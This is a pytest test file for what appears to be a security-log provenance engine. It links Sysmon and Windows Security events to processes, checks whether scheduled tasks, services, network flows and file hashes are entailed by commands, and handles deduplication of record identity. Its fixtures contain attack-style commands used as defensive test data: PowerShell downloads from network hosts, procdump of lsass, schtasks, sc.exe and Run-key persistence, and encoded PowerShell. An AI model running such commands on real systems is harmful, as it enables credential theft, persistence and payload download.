DRAFTS = json.loads((ROOT / "evaluation/scenarios/drafts_for_review/qwen_roles_drafts_v7.json").read_text(encoding="utf-8"))


def _draft(i):
    s = DRAFTS["scenarios"][i]
    return s, [NormalizedEvent.model_validate(e) for e in s["events"]]


@pytest.mark.parametrize("i", range(5))
def test_drafts_have_no_malformed_duplicate_or_colliding_records(i):
    _, evs = _draft(i)
    res = analyze_provenance(evs)
    assert not res.malformed and not res.duplicates and not res.collisions


def test_draft5_matches_the_frozen_draft_facts():
    s, evs = _draft(4)
    res = analyze_provenance(evs)
    ds = s["draft_id"]
    pk = res.process_identity[f"{ds}:2"].key
    assert res.proxy_attribution == {f"{ds}:4": pk}                      # attributed (one candidate process)
    assert transfer_confirmations(pk, res) == [f"{ds}:4"]                # == frozen activity_states transfer evidence
    roots = {b.root for u in (f"{ds}:3", f"{ds}:5") for b in res.bis_of(u)}
    assert roots == {f"PI:{pk}"}                                         # == frozen red-flag root (one PI)


def test_draft3_uses_the_fallback_identity_and_draft1_one_auth_key():
    s3, e3 = _draft(2)
    r3 = analyze_provenance(e3)
    assert r3.process_identity[f"{s3['draft_id']}:1"].kind == "start"
    s1, e1 = _draft(0)
    r1 = analyze_provenance(e1)
    auth = [b for b in r1.behaviour_instances if b.kind == "authentication"]
    assert len(auth) == 1 and len(auth[0].record_uids) == 13             # 12 failures + the success, one key


# =========================================================================== review closure: IP-1, IP-3, IP-5, IP-6
SYS32_SVC = r"C:\Windows\System32\svchost.exe"
PUB_SVC = r"C:\Users\Public\svchost.exe"


def net(uid, ts, pid, image, host="ws44", dst="1.1.1.1"):
    return ev(uid, ts, category="network_connection", hostname=host, process_id=pid, process_name=image, dest_ip=dst,
              dest_port=443, provider="GenericNet")


@pytest.mark.parametrize("image,expect", [(SYS32_SVC, None), (PUB_SVC, "c2"), ("svchost.exe", "c2"), ("SVCHOST.EXE", "c2")])
def test_ip1_same_base_name_in_another_directory_never_selects_an_earlier_process(image, expect):
    """IP-1: PID 500 is reused by a same-named binary in another directory (no termination logged). The candidate is fixed by
    (host, PID, time): only the latest creation can hold the PID. A full path naming the EARLIER image is a mismatch, never a
    link to the earlier process; a bare name can only confirm the latest creation."""
    c1 = sec4688("c1", t(0), 500, SYS32_SVC, "svchost.exe -k netsvcs")
    c2 = sec4688("c2", t(100), 500, PUB_SVC, "svchost.exe -k x")
    res = analyze_provenance([c1, c2, net("n", t(150), 500, image)])
    pk = res.process_identity["x:n"]
    assert pk.key != res.process_identity["x:c1"].key
    if expect is None:
        assert pk.kind == "unanchored" and process_attribution("x:n", res) is None
        assert any(f.kind == "anchor_image_mismatch" and f.record_uids == ["x:n"] for f in res.flags)
    else:
        assert pk.key == res.process_identity["x:c2"].key and pk.kind == "start"


def test_ip1_bare_name_cannot_choose_between_equally_latest_same_name_creations():
    """IP-1 + IP-2: two creations of PID 500 at the same instant, same base name, different directories -> ambiguous."""
    c1 = sec4688("c1", t(0), 500, SYS32_SVC, "a")
    c2 = sec4688("c2", t(0), 500, PUB_SVC, "b")
    res = analyze_provenance([c1, c2, net("n", t(5), 500, "svchost.exe")])
    assert res.process_identity["x:n"].kind == "unanchored"
    assert any(f.kind == "anchor_ambiguous" and f.record_uids == ["x:n"] for f in res.flags)


def test_ip1_concurrent_same_name_processes_are_separated_by_pid_and_host():
    c1 = sec4688("c1", t(0), 500, SYS32_SVC, "a")
    c2 = sec4688("c2", t(1), 600, PUB_SVC, "b")
    c3 = sec4688("c3", t(2), 600, SYS32_SVC, "c", host="ws45")
    recs = [c1, c2, c3, net("n", t(5), 600, "svchost.exe"), net("m", t(5), 700, "svchost.exe"),
            net("h", t(5), 500, "svchost.exe", host="ws46")]
    res = analyze_provenance(recs)
    assert res.process_identity["x:n"].key == res.process_identity["x:c2"].key        # PID + host decide; the name only confirms
    assert res.process_identity["x:m"].kind == "unanchored"                           # no creation of PID 700
    assert res.process_identity["x:h"].kind == "unanchored"                           # no creation on ws46


@pytest.mark.parametrize("a,b,ok", [(SYS32_SVC, PUB_SVC, False), (SYS32_SVC, SYS32_SVC.upper(), True),
                                    ("svchost.exe", PUB_SVC, True), ("svchost", PUB_SVC, False), (None, PUB_SVC, False)])
def test_ip1_images_match_is_only_a_consistency_check(a, b, ok):
    assert prov.images_match(a, b) is ok


def test_ip1_4688_sysmon1_merge_needs_the_full_image_not_a_base_name():
    s = sysmon1("s", t(0), 6602, PS, G_PS, "powershell -c x", ppid=2210)
    res = analyze_provenance([s, sec4688("a", t(1), 6602, "powershell.exe", "powershell -c x", ppid=2210)])
    assert res.merges == []


def sc7045(uid, ts, svc, host="ws44"):
    return ev(uid, ts, event_id=7045, hostname=host, provider=prov.SCM, channel="System", category="service_installation",
              metadata={"EventRecordID": abs(hash(uid)) % 10**6, "ServiceName": svc})


@pytest.mark.parametrize("task,cmd,entailed", [
    ("\\Updater", "schtasks /create /tn Updater /tr C:\\u.exe", True),                            # exact
    ("\\Updater", 'schtasks /create /tn "Updater" /tr C:\\u.exe', True),                          # exact, quoted
    ("\\Updater", "schtasks /create /tn \\Updater /tr C:\\u.exe", True),                          # exact, logged form
    ("\\Folder\\Updater", "schtasks /create /tn Folder\\Updater", True),                          # exact, folder path
    ("\\Updater", 'powershell -c "Register-ScheduledTask -TaskName \\"Updater\\" -Action $a"', True),  # escaped quotes
    ("\\Updater", "powershell -EncodedCommand " + b64ps("Register-ScheduledTask -TaskName 'Updater' -Action $a"), True),
    ("\\Updater Service", 'schtasks /create /tn "Updater Service"', True),                       # name with a space
    ("\\Updater", "schtasks /create /tn UpdaterX", False),                                        # substring collisions
    ("\\Updater", "schtasks /create /tn MyUpdater", False),
    ("\\Updater", "schtasks /create /tn Updater-old", False),
    ("\\Updater", "schtasks /create /tn Updater.bak", False),
    ("\\Updater", "schtasks /create /tn Updater_2", False),
    ("\\Updater", 'schtasks /create /tn "Updater Service"', False),
    ("\\Service", 'schtasks /create /tn "Updater Service"', False),
    ("\\Updater", "schtasks /create /tn \\Folder\\Updater", False),                               # another folder
    ("\\Folder\\Updater", "schtasks /create /tn Updater", False)])
def test_ip3_task_name_must_match_whole_never_as_a_substring(task, cmd, entailed):
    p = sysmon1("p", t(0), 4, r"C:\Windows\System32\schtasks.exe", "{gt}", cmd)
    res = analyze_provenance([p, sec4698("task", t(1), task)])
    b = bis_of(res, "task", "service_task")[0]
    assert b.entailed is entailed
    assert b.root == (f"PI:{res.process_identity['x:p'].key}" if entailed else f"BI:{b.bi_id}")


@pytest.mark.parametrize("cmd,entailed", [("sc.exe create WinUpd binPath= C:\\u.exe", True),
                                          ("New-Service -Name 'WinUpd' -BinaryPathName C:\\u.exe", True),
                                          ("sc.exe create WinUpdate binPath= C:\\u.exe", False),
                                          ("sc.exe create Win binPath= C:\\WinUpd2.exe", False)])
def test_ip3_service_name_must_match_whole(cmd, entailed):
    p = sysmon1("p", t(0), 4, r"C:\Windows\System32\sc.exe", "{gs}", cmd)
    res = analyze_provenance([p, sc7045("svc", t(1), "WinUpd")])
    assert bis_of(res, "svc", "service_task")[0].entailed is entailed


def test_ip3_a_similarly_named_unrelated_process_neither_entails_nor_creates_ambiguity():
    real = sysmon1("real", t(0), 4, r"C:\Windows\System32\schtasks.exe", "{gr}", "schtasks /create /tn Updater /tr C:\\u.exe")
    other = sysmon1("other", t(1), 5, r"C:\Windows\System32\schtasks.exe", "{go}", "schtasks /query /tn UpdaterHelper")
    res = analyze_provenance([real, other, sec4698("task", t(2), "\\Updater")])
    b = bis_of(res, "task", "service_task")[0]
    assert b.entailed and b.root == f"PI:{res.process_identity['x:real'].key}"
    assert not any(f.kind.startswith("service_task") for f in res.flags)


@pytest.mark.parametrize("case", ["two_exact_namers", "anchored_plus_unanchored", "only_unanchored", "other_host", "after_record"])
def test_ip3_multiple_or_unusable_candidates_fail_closed(case):
    cmd = "schtasks /create /tn Updater /tr C:\\u.exe"
    real = sysmon1("real", t(0), 4, r"C:\Windows\System32\schtasks.exe", "{gr}", cmd)
    unanch = sec4688("u", t(1), 77, None, cmd)                     # no image -> no fallback identity -> UNANCHORED
    recs = {"two_exact_namers": [real, sysmon1("b", t(1), 5, r"C:\Windows\System32\schtasks.exe", "{gb}", cmd)],
            "anchored_plus_unanchored": [real, unanch],
            "only_unanchored": [unanch],
            "other_host": [sysmon1("oh", t(0), 4, r"C:\Windows\System32\schtasks.exe", "{gh}", cmd, host="ws99")],
            "after_record": [sysmon1("late", t(10), 4, r"C:\Windows\System32\schtasks.exe", "{gl}", cmd)]}[case]
    res = analyze_provenance(recs + [sec4698("task", t(5), "\\Updater")])
    b = bis_of(res, "task", "service_task")[0]
    assert b.entailed is False and b.root == f"BI:{b.bi_id}" and b.process_key is None
    expected_flag = {"two_exact_namers": "service_task_entailment_ambiguous", "anchored_plus_unanchored":
                     "service_task_entailment_ambiguous", "only_unanchored": "service_task_namer_unanchored"}.get(case)
    assert [f.kind for f in res.flags if f.kind.startswith("service_task")] == ([expected_flag] if expected_flag else [])


@pytest.mark.parametrize("artifact,text,kind,ok", [
    ("10.0.0.1", "iwr http://10.0.0.15/a", "address", False),
    ("10.0.0.1", "iwr http://110.0.0.1/a", "address", False),
    ("10.0.0.1", "iwr http://10.0.0.1.nip.io/a", "address", False),
    ("10.0.0.1", "iwr http://10.0.0.1:8080/a", "address", True),
    ("10.0.0.1", "copy \\\\10.0.0.1\\share\\a .", "address", True),
    ("C:\\u\\a.exe", "copy x C:\\u\\a.exe.bak", "path", False),
    ("C:\\u\\a", "copy x C:\\u\\a\\b.exe", "path", False),
    ("C:\\u\\a.exe", "copy x 'C:\\u\\a.exe';", "path", True),
    ("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
     "key", False),
    ("lsass.exe", "procdump -ma notlsass.exe", "image", False),
    ("lsass.exe", "procdump -ma C:\\Windows\\System32\\lsass.exe", "image", True),
    ("Updater", "UPDATER", "name", True)])                                                         # IP-5 case-insensitive
def test_ip5_literal_appearance_is_the_whole_artifact(artifact, text, kind, ok):
    assert prov.appears_literally(artifact, text, kind) is ok


def test_ip5_destination_prefix_of_another_address_is_not_entailed():
    res = analyze_provenance([sysmon1("p", t(0), 1, PS, "{g}", "powershell -c iwr http://10.0.0.15/a"),
                              sysmon3("n", t(1), 1, PS, "{g}", dst="10.0.0.1")])
    b = bis_of(res, "n", "network_flow")[0]
    assert b.entailed is False and b.root == f"BI:{b.bi_id}"


def test_ip5_hash_tie_needs_the_whole_hashed_path_in_the_command():
    """Row 9k family: a hash of C:\\Users\\Public\\inv.ps is not the path inv.ps1 named by the downloading command."""
    r = _tie(download_scenario([edr("h", t(11), G_PS, "C:\\Users\\Public\\inv.ps", SHA_A)]))
    assert not r.tied and "not the path named" in r.reason


def _auth(uid, ts, src="203.0.113.88", user="backupadmin", cat="auth_failure", eid=4625):
    return ev(uid, ts, category=cat, event_id=eid, provider=SEC, channel="Security", hostname="srv07", source_ip=src,
              username=user, metadata={"EventRecordID": abs(hash(uid)) % 10**6})


def test_ip6_one_key_in_two_separated_windows_is_one_prov_bi_that_keeps_every_record_time():
    """IP-6: PROV groups one (target host, source IP, account) key and does NOT window it. Two bursts of 10 failures a day apart
    stay one PROV BI; each record keeps its own timestamp and ordering key, so AGG's 10-min (P1) and 30-min (P1S) windows can
    separate them. Both bursts share one observable (the authentication key), so under I-1 ('observables differ') they can
    never corroborate each other, whether or not AGG splits them into separate pattern instances."""
    day = 86400
    w1 = [_auth(f"a{i}", t(i * 30)) for i in range(10)]
    w2 = [_auth(f"b{i}", t(day + i * 30)) for i in range(10)]
    res = analyze_provenance(w2 + w1)
    auth = [b for b in res.behaviour_instances if b.kind == "authentication"]
    assert len(auth) == 1 and len(auth[0].record_uids) == 20
    times = sorted(res.records[u].timestamp for u in auth[0].record_uids)
    assert times[9] - times[0] <= timedelta(minutes=10)                       # burst 1 fits one 10-min window
    assert times[19] - times[10] <= timedelta(minutes=10)                     # burst 2 fits another
    assert times[10] - times[9] > timedelta(minutes=30)                       # no 10-min or 30-min window spans both
    attrs = evidence_attributes(auth[0])
    assert attrs.observable == "AUTH:srv07|203.0.113.88|backupadmin"
    assert attrs.behaviour_root == f"BI:{auth[0].bi_id}"                     # replaced by the pattern root in AGG (§5.1(3))


def test_ip6_another_source_or_account_is_another_bi_and_observable():
    res = analyze_provenance([_auth("a", t(0)), _auth("b", t(1), src="203.0.113.89"), _auth("c", t(2), user="other"),
                              _auth("d", t(3), user="BACKUPADMIN")])
    obs = sorted(evidence_attributes(b).observable for b in res.behaviour_instances if b.kind == "authentication")
    assert obs == ["AUTH:srv07|203.0.113.88|backupadmin", "AUTH:srv07|203.0.113.88|other", "AUTH:srv07|203.0.113.89|backupadmin"]


def test_file_hash_bi_has_key_pi_path_hash_and_is_entailed_by_the_path():
    """§5.1(3): file hash BI (PI, path, hash); entailed when the hashed path appears in the command."""
    res = analyze_provenance(download_scenario([sysmon_hash("h", t(11), 15, G_PS, r"C:\Users\Public\inv.ps1", "SHA256=" + SHA_A)]))
    b = bis_of(res, "h", "file_hash")[0]
    pk = res.process_identity["x:p"].key
    assert b.key == [pk, r"c:\users\public\inv.ps1", SHA_A] and b.observable == SHA_A
    assert b.entailed and b.root == f"PI:{pk}"
    res2 = analyze_provenance([sysmon1("p", t(0), 1, PS, "{g}", "powershell -c Get-Date"),
                               sysmon_hash("h", t(1), 15, "{g}", r"C:\d\a.ps1", "SHA256=" + SHA_A)])
    b2 = bis_of(res2, "h", "file_hash")[0]
    assert b2.entailed is False and b2.root == f"BI:{b2.bi_id}"


def test_sysmon3_reverse_dns_host_name_is_never_used_for_matching():
    """§5.1(4): Sysmon 3 host names come from reverse DNS and are never used for exact matching - the flow's destination is
    the IP, so a command naming only the host name does not entail it."""
    n = sysmon3("n", t(1), 1, PS, "{g}", dst="203.0.113.50")
    n.metadata["DestinationHostname"] = "updates.example"
    res = analyze_provenance([sysmon1("p", t(0), 1, PS, "{g}", "powershell -c iwr http://updates.example/a"), n])
    b = bis_of(res, "n", "network_flow")[0]
    assert b.entailed is False and b.observable == "OBS:203.0.113.50"


# =========================================================================== IP-9 / R-9: native vs reference identity
def lin(uid, ref, user="backupadmin", srid=None, provider="LinuxAuth", ds=None):
    """A non-Windows authentication failure as imported from a file; `ref` is the ingestion-assigned record_ref."""
    md = {"source_record_id": srid} if srid else {}
    return NormalizedEvent(event_uid=uid, dataset=ds or uid.split(":")[0], record_ref=ref, timestamp=T0, hostname="srv07",
                           source_ip="203.0.113.88", username=user, provider=provider, category="auth_failure", metadata=md)


def _auth_count(res):
    return sum(len(b.record_uids) for b in res.behaviour_instances if b.kind == "authentication")


def _ident(res):
    return (sorted(res.records), res.duplicates, res.collisions, [g.model_dump() for g in res.collision_groups],
            sorted((f.kind, f.record_uids) for f in res.flags if "collision" in f.kind))


def test_r9_record_ref_is_a_reference_identity_never_a_native_one():
    plain = lin("a:3", "a.jsonl#3")
    assert event_record_identity(plain).kind == "none" and not event_record_identity(plain).native
    assert event_record_identity(plain).key == () and event_record_identity(plain).reference == ("LinuxAuth", "a.jsonl#3")
    native = lin("a:3", "a.jsonl#3", srid="sshd-1001")
    assert event_record_identity(native).kind == "source" and event_record_identity(native).key == ("LinuxAuth", "sshd-1001")
    assert event_record_identity(native).reference == ("LinuxAuth", "a.jsonl#3")
    win = sysmon1("w", t(0), 1, PS, "{g}", rid=5)
    assert event_record_identity(win).kind == "windows" and event_record_identity(win).reference == (SYSMON, "x.jsonl#w")
    # the native identity never depends on the ingestion reference
    for e in (native, win):
        other = e.model_copy(update={"record_ref": "elsewhere.jsonl#99", "event_uid": "z:1"})
        assert event_record_identity(other).key == event_record_identity(e).key


@pytest.mark.parametrize("srid", [None, "sshd-1001"])
def test_r9_case_a_same_record_from_two_files_counts_once(srid):
    a, b = lin("a:3", "a.jsonl#3", srid=srid), lin("b:7", "b.jsonl#7", srid=srid)
    for order in ([a, b], [b, a]):
        res = analyze_provenance(order)
        assert sorted(res.records) == ["a:3"] and res.duplicates == {"b:7": "a:3"}
        assert res.collisions == [] and _auth_count(res) == 1


@pytest.mark.parametrize("case", ["B_different_record", "C_changed_content"])
@pytest.mark.parametrize("srid,kinds,flag", [(None, ["reference"], "record_reference_collision"),
                                             ("sshd-1001", ["reference", "source"], "record_identity_collision")])
def test_r9_cases_b_and_c_same_reference_different_content_kept_and_flagged(case, srid, kinds, flag):
    a = lin("x:3", "x.jsonl#3", srid=srid)
    b = lin("y:3", "x.jsonl#3", user="svc_sql" if case == "B_different_record" else "backupadm1n", srid=srid)
    for order in ([a, b], [b, a]):
        res = analyze_provenance(order)
        assert sorted(res.records) == ["x:3", "y:3"] and res.duplicates == {}      # both kept, never merged
        assert res.collisions == [["x:3", "y:3"]]
        assert [g.identity_kinds for g in res.collision_groups] == [kinds] and res.collision_groups[0].distinct_raw_hashes == 2
        assert [(f.kind, f.record_uids) for f in res.flags if "collision" in f.kind] == [(flag, ["x:3", "y:3"])]   # one flag


def test_r9_same_reference_but_distinct_native_ids_is_a_reference_collision_only():
    a = lin("x:3", "x.jsonl#3", srid="sshd-1001")
    b = lin("y:3", "x.jsonl#3", srid="sshd-1002")
    res = analyze_provenance([a, b])
    assert sorted(res.records) == ["x:3", "y:3"] and [g.identity_kinds for g in res.collision_groups] == [["reference"]]


@pytest.mark.parametrize("srid", [None, "sshd-1001"])
def test_r9_case_d_same_content_different_reference_counts_once(srid):
    a, b = lin("x:3", "x.jsonl#3", srid=srid), lin("x:4", "x.jsonl#4", srid=srid)
    res = analyze_provenance([b, a])
    assert sorted(res.records) == ["x:3"] and res.duplicates == {"x:4": "x:3"} and res.collisions == [] and _auth_count(res) == 1


def test_r9_case_d_prime_distinct_native_ids_are_two_records():
    a, b = lin("x:3", "x.jsonl#3", srid="sshd-1001"), lin("x:4", "x.jsonl#4", srid="sshd-1002")
    res = analyze_provenance([a, b])
    assert sorted(res.records) == ["x:3", "x:4"] and not res.duplicates and not res.collisions and _auth_count(res) == 2


def test_r9_identities_are_per_provider():
    # same record_ref under two providers: different reference identities, no collision
    a, b = lin("x:3", "x.jsonl#3"), lin("y:3", "x.jsonl#3", user="svc_sql", provider="OtherAuth")
    res = analyze_provenance([a, b])
    assert sorted(res.records) == ["x:3", "y:3"] and not res.collisions
    # same source_record_id under two providers: different native identities; the provider is in the raw hash, so not duplicates
    c, d = lin("x:5", "x.jsonl#5", srid="r-1"), lin("y:5", "y.jsonl#5", srid="r-1", provider="OtherAuth")
    res = analyze_provenance([c, d])
    assert sorted(res.records) == ["x:5", "y:5"] and not res.duplicates and not res.collisions


def test_r9_a_duplicate_import_cannot_hide_a_collision():
    """A (ref R1, content X), B (ref R2, X) and C (ref R2, Y): B is a duplicate of A, and R2 still collides (computed before
    duplicate suppression). Every content is kept: X through its representative A, Y as C."""
    a = lin("a:1", "a.jsonl#1")
    b = lin("b:2", "b.jsonl#2")
    c = lin("c:2", "b.jsonl#2", user="svc_sql")
    for order in ([a, b, c], [c, b, a], [b, c, a]):
        res = analyze_provenance(order)
        assert sorted(res.records) == ["a:1", "c:2"] and res.duplicates == {"b:2": "a:1"}
        assert res.collisions == [["b:2", "c:2"]] and res.collision_groups[0].identity_kinds == ["reference"]


def test_r9_reimport_of_the_same_line_is_a_duplicate_not_a_collision():
    a, a2 = lin("a:1", "a.jsonl#1"), lin("a2:1", "a.jsonl#1")
    res = analyze_provenance([a2, a])
    assert sorted(res.records) == ["a2:1"] and res.duplicates == {"a:1": "a2:1"} and not res.collisions   # ordering-key tie-break


def test_r9_native_collision_lists_every_member_including_duplicates():
    w = sysmon3("w", t(0), 1, PS, "{g}")
    w_copy = w.model_copy(update={"event_uid": "x:w2", "record_ref": "reingest.jsonl#1"})
    w_changed = w.model_copy(update={"event_uid": "x:w3", "record_ref": "x.jsonl#w3", "dest_port": 443})
    res = analyze_provenance([w_changed, w_copy, w])
    assert sorted(res.records) == ["x:w", "x:w3"] and res.duplicates == {"x:w2": "x:w"}
    assert res.collisions == [["x:w", "x:w2", "x:w3"]] and res.collision_groups[0].identity_kinds == ["windows"]


def test_r9_windows_records_colliding_on_both_identities_get_one_flag():
    w = sysmon3("w", t(0), 1, PS, "{g}")
    w_changed = w.model_copy(update={"event_uid": "x:w3", "dest_port": 443})          # same ERI and same record_ref
    res = analyze_provenance([w, w_changed])
    assert [g.identity_kinds for g in res.collision_groups] == [["reference", "windows"]]
    assert [f.kind for f in res.flags if "collision" in f.kind] == ["record_identity_collision"]


def test_r9_identity_outputs_are_permutation_invariant():
    recs = [lin("a:1", "a.jsonl#1"), lin("b:2", "b.jsonl#2"), lin("c:2", "b.jsonl#2", user="svc_sql"),
            lin("d:3", "d.jsonl#3", srid="s-1"), lin("e:9", "e.jsonl#9", srid="s-1"), lin("f:3", "d.jsonl#3", srid="s-1", user="v"),
            lin("g:4", "g.jsonl#4", srid="s-2"), lin("h:4", "h.jsonl#4", srid="s-3"), lin("i:5", "x.jsonl#5", provider="OtherAuth")]
    ref = _ident(analyze_provenance(recs))
    rnd = random.Random(9)
    for _ in range(25):
        shuffled = recs[:]
        rnd.shuffle(shuffled)
        assert _ident(analyze_provenance(shuffled)) == ref
    records, dups, colls, groups, flags = ref
    assert dups == {"b:2": "a:1", "e:9": "d:3"}
    assert colls == [["b:2", "c:2"], ["d:3", "e:9", "f:3"], ["d:3", "f:3"]]
    assert [g["identity_kinds"] for g in groups] == [["reference"], ["source"], ["reference"]]
